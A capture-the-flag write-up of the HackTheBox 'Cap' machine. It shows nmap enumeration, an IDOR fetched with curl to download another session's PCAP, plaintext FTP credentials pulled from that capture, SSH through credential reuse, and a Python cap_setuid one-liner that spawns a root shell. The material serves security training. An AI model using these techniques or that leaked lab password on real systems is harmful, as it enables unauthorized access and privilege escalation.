# Cap — HackTheBox Writeup

| Field | Detail |
|---|---|
| **OS** | Linux |
| **Difficulty** | Easy |
| **Status** | Retired |
| **IP** | 10.10.10.245 |

---

## Box Info

Cap is a Linux machine running a network monitoring web app that exposes captured PCAP files. The path to root involves an IDOR vulnerability to read someone else's packet capture, extract plaintext FTP credentials from it, SSH in with those creds, and abuse a Python `cap_setuid` Linux capability for privilege escalation.

---

## Enumeration

### Nmap

```bash
nmap -sC -sV -oN nmap/initial 10.10.10.245
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    gunicorn
```

Three services. FTP is open — credentials we find later will be used here. HTTP is the juicy one.

### Web Enumeration

The site is a network monitoring dashboard. Navigating to it while logged in as the default user redirected to `/data/1` — a download endpoint for PCAP files.

**IDOR on `/data/<id>`:**

The endpoint increments an integer ID. Requesting `/data/0` (the first capture ever made on the machine) returned a PCAP from a different user session.

```bash
curl http://10.10.10.245/data/0 -o capture0.pcap
```

### Wireshark Analysis

Opened `capture0.pcap` in Wireshark and filtered for FTP:

```
ftp
```

In the packet stream, found plaintext FTP authentication:

```
USER nathan
PASS Buck3tH4TF0RM3!
```

FTP transfers credentials in cleartext — there is no encryption.

---

## Foothold

Tried the credentials over SSH (same username/password reuse is common):

```bash
ssh nathan@10.10.10.245
# Password: Buck3tH4TF0RM3!
```

Shell as `nathan`. User flag in `/home/nathan/user.txt`.

---

## Privilege Escalation

Checked for unusual Linux capabilities:

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/python3.8 = cap_setuid,cap_setgid+eip
```

`cap_setuid` on Python means a Python process can call `os.setuid(0)` to become root — no SUID bit, no sudo, just a capability flag.

```bash
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

Root shell. Flag in `/root/root.txt`.

---

## Key Learnings

- **IDOR vulnerabilities** are easy to miss when developers trust user-supplied IDs without access control checks
- **FTP is unencrypted** — credentials in PCAP captures are plaintext; use SFTP instead
- **Linux capabilities** are a common privesc vector that `linpeas.sh` catches but manual `getcap -r /` always confirms
- **Credential reuse** (FTP → SSH) is extremely common on CTFs and in real pentests

---

## Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service enumeration |
| curl | Manual IDOR exploitation to download PCAP |
| Wireshark | Packet capture analysis, FTP credential extraction |
| LinPEAS | Post-exploitation enumeration (capabilities check) |
| Python3 | `cap_setuid` abuse for root shell |